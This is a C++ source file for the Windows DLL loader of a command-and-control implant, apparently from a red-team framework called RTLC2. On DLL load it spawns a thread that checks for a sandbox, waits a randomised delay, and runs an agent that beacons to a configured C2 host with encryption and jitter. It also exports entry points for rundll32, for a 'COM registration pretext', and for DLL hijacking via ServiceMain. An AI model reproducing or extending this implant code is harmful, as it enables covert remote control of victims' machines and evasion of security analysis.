#ifdef _WIN32
#include <windows.h>
#include "config.h"
#include "agent.h"
#include "evasion.h"
#include <cstdlib>

static volatile LONG g_started = 0;

static void StartAgent() {
    // Prevent double execution (DllMain thread + exported function)
    if (InterlockedCompareExchange(&g_started, 1, 0) != 0)
        return;

#if RTLC2_SANDBOX_EVASION
    if (rtlc2::evasion::IsSandbox())
        return;
#endif

    rtlc2::AgentConfig config;
    config.c2_host        = RTLC2_C2_HOST;
    config.c2_port        = RTLC2_C2_PORT;
    config.use_tls        = RTLC2_USE_TLS;
    config.sleep_interval = RTLC2_SLEEP_SEC;
    config.jitter         = RTLC2_JITTER_PCT;
    config.aes_key        = RTLC2_AES_KEY_HEX;
    config.user_agent     = RTLC2_USER_AGENT;

    rtlc2::Agent agent(config);
    agent.Run();
}

static DWORD WINAPI AgentThread(LPVOID lpParam) {
    (void)lpParam;

#if RTLC2_DELAY_EXEC
    // Short async delay - safe in background thread, never in DllMain
    Sleep(2000 + (GetTickCount() % 3000));
#endif

    StartAgent();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    (void)lpvReserved;

    switch (fdwReason) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hinstDLL);
            CreateThread(NULL, 0, AgentThread, NULL, 0, NULL);
            break;
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}

// rundll32.exe agent.dll,StartW
extern "C" __declspec(dllexport)
void CALLBACK StartW(HWND hwnd, HINSTANCE hinst, LPWSTR lpszCmdLine, int nCmdShow) {
    (void)hwnd; (void)hinst; (void)lpszCmdLine; (void)nCmdShow;
    StartAgent();
}

// rundll32.exe agent.dll,DllRegisterServer (COM registration pretext)
extern "C" __declspec(dllexport)
HRESULT DllRegisterServer(void) {
    CreateThread(NULL, 0, AgentThread, NULL, 0, NULL);
    return S_OK;
}

// DLL hijacking: common export name that many apps load
extern "C" __declspec(dllexport)
void CALLBACK ServiceMain(DWORD dwArgc, LPWSTR* lpszArgv) {
    (void)dwArgc; (void)lpszArgv;
    StartAgent();
}

#endif // _WIN32
